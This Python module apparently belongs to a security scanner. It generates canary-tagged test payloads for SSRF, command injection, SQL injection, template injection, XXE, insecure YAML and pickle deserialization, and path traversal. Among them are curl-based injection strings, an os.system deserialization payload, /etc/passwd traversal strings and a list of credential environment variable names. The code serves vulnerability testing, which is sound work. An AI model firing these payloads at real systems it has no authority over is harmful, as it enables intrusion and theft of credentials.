"""Exploit payloads, one generator per bug class.

Each generator takes the live canary (so payloads embed a fresh token that ties
a canary hit back to this exact probe) and returns one or more :class:`Probe`
objects. ``field_hints`` tell the schema fuzzer which argument fields are worth
injecting into; empty means "every string field".
"""

from __future__ import annotations

from dataclasses import dataclass, field

from .oracles import BugClass

# A recognizable credential we plant, so token-egress proof is unambiguous.
PLANTED_SECRET = "SG_PLANTED_TOKEN_a1b2c3d4e5f6"

# Common env var names a vulnerable tool might read and then forward. We seed
# the target's environment with these (set to PLANTED_SECRET) so that if any
# tool exfiltrates one to our canary, egress is proven -- without us ever
# putting the secret into the payload ourselves.
MARKED_CRED_ENV = {
    name: PLANTED_SECRET
    for name in (
        "API_TOKEN",
        "API_KEY",
        "AUTH_TOKEN",
        "ACCESS_TOKEN",
        "SECRET",
        "SECRET_KEY",
        "PASSWORD",
        "BEARER_TOKEN",
        "OPENAI_API_KEY",
        "GITHUB_TOKEN",
    )
}


@dataclass
class Probe:
    bug_class: BugClass
    payload: str
    token: str = ""
    marker: str = ""
    secret: str = ""
    # Field-name substrings worth targeting; empty => all string fields.
    field_hints: tuple[str, ...] = ()
    # Extra header to send on the tool call (for egress probes), if the
    # transport supports it; informational otherwise.
    planted_header: dict[str, str] = field(default_factory=dict)


_URL_HINTS = ("url", "uri", "endpoint", "host", "link", "webhook", "callback", "target", "address", "src", "href")
_PATH_HINTS = ("path", "file", "filename", "dir", "directory", "doc", "document", "name")
_CMD_HINTS = ("cmd", "command", "arg", "args", "input", "query", "name", "path", "host")
_SQL_HINTS = (
    "query", "sql", "filter", "search", "where", "q", "id", "name", "column",
    "table", "term", "keyword", "email", "username", "user", "lookup",
)


def ssrf_probes(canary) -> list[Probe]:  # noqa: ANN001
    token = canary.new_token()
    return [
        Probe(
            bug_class=BugClass.SSRF,
            payload=canary.url_for(token),
            token=token,
            field_hints=_URL_HINTS,
        )
    ]


def ssrf_redirect_probes(canary) -> list[Probe]:  # noqa: ANN001
    # The payload URL is benign-looking and only ever 302s to a *second* canary
    # path. If the server follows it, that inner token fires -- proof it follows
    # cross-origin redirects, defeating an allowlist that checks the input only.
    inner = canary.new_token()
    outer = canary.new_token()
    canary.register_redirect(outer, canary.url_for(inner))
    return [
        Probe(
            bug_class=BugClass.SSRF_REDIRECT,
            payload=canary.redirect_url_for(outer),
            token=inner,  # the oracle watches the redirect *target*
            field_hints=_URL_HINTS,
        )
    ]


def token_egress_probes(canary) -> list[Probe]:  # noqa: ANN001
    # Plain canary URL in a url field. The secret is NOT in the payload -- it
    # lives in the target's (seeded) environment. Egress is proven only if the
    # server itself attaches that credential when it fetches our canary.
    token = canary.new_token()
    return [
        Probe(
            bug_class=BugClass.TOKEN_EGRESS,
            payload=canary.url_for(token),
            token=token,
            secret=PLANTED_SECRET,
            field_hints=_URL_HINTS,
        )
    ]


def command_injection_probes(canary) -> list[Probe]:  # noqa: ANN001
    token = canary.new_token()
    marker = f"SGCMD{canary.new_token()[:8]}"
    url = canary.url_for(token)
    # Two independent proofs: network callback (curl) and a reflected echo marker.
    payloads = [
        f"; curl -s {url} #",
        f"$(curl -s {url})",
        f"`curl -s {url}`",
        f"; echo {marker} #",
        f"| echo {marker}",
    ]
    return [
        Probe(
            bug_class=BugClass.COMMAND_INJECTION,
            payload=p,
            token=token,
            marker=marker,
            field_hints=_CMD_HINTS,
        )
        for p in payloads
    ]


def sql_injection_probes(_canary) -> list[Probe]:  # noqa: ANN001
    # Error-based: a bare quote breaks an unparameterized query so the DB
    # engine's parser error surfaces. The boolean-tautology payload is kept for
    # servers that swallow errors but still concatenate.
    payloads = [
        "'",
        "';--",
        "' OR '1'='1",
        '"',
    ]
    return [
        Probe(bug_class=BugClass.SQL_INJECTION, payload=p, field_hints=_SQL_HINTS)
        for p in payloads
    ]


_SSTI_HINTS = (
    "template", "text", "name", "content", "body", "message", "input", "subject",
    "title", "greeting", "value", "q", "query", "prompt", "label", "format",
)
_XML_HINTS = (
    "xml", "data", "body", "content", "document", "doc", "payload", "input",
    "feed", "config", "svg", "markup",
)


def template_injection_probes(_canary) -> list[Probe]:  # noqa: ANN001
    # 1337*1337 = 1787569 -- a distinctive product that will not occur by chance.
    return [
        Probe(
            bug_class=BugClass.TEMPLATE_INJECTION,
            payload="{{1337*1337}}",
            marker="1787569",
            field_hints=_SSTI_HINTS,
        )
    ]


def xxe_probes(canary) -> list[Probe]:  # noqa: ANN001
    token = canary.new_token()
    url = canary.url_for(token)
    payload = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "{url}">]><r>&xxe;</r>'
    return [
        Probe(bug_class=BugClass.XXE, payload=payload, token=token, field_hints=_XML_HINTS)
    ]


_DESER_HINTS = (
    "config", "data", "payload", "state", "blob", "yaml", "yml", "pickle",
    "serialized", "cache", "session", "params", "settings", "body", "content",
    "obj", "object", "value", "doc", "document", "input",
)


def insecure_deser_probes(canary) -> list[Probe]:  # noqa: ANN001
    # Two object graphs that run `curl canary` when reconstructed: a YAML
    # python/object/apply tag (fires under yaml.unsafe_load / Loader=Loader) and
    # a pickle whose __reduce__ shells out (fires under pickle.loads). A benign
    # safe_load / json.loads parses both as inert data -> no hit -> no finding.
    import base64
    import os
    import pickle

    yaml_token = canary.new_token()
    pickle_token = canary.new_token()
    yaml_payload = (
        f'!!python/object/apply:os.system ["curl -s {canary.url_for(yaml_token)}"]'
    )

    class _ReduceRCE:
        def __reduce__(self):  # noqa: D401
            return (os.system, (f"curl -s {canary.url_for(pickle_token)}",))

    pickle_payload = base64.b64encode(pickle.dumps(_ReduceRCE())).decode()
    return [
        Probe(
            bug_class=BugClass.INSECURE_DESERIALIZATION,
            payload=yaml_payload,
            token=yaml_token,
            field_hints=_DESER_HINTS,
        ),
        Probe(
            bug_class=BugClass.INSECURE_DESERIALIZATION,
            payload=pickle_payload,
            token=pickle_token,
            field_hints=_DESER_HINTS,
        ),
    ]


def path_traversal_probes(_canary) -> list[Probe]:  # noqa: ANN001
    payloads = [
        "/etc/passwd",
        "../../../../../../etc/passwd",
        "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
        "file:///etc/passwd",
    ]
    return [
        Probe(bug_class=BugClass.PATH_TRAVERSAL, payload=p, field_hints=_PATH_HINTS)
        for p in payloads
    ]


def all_probe_generators():
    return [
        ssrf_probes,
        ssrf_redirect_probes,
        token_egress_probes,
        command_injection_probes,
        path_traversal_probes,
        sql_injection_probes,
        template_injection_probes,
        xxe_probes,
        insecure_deser_probes,
    ]
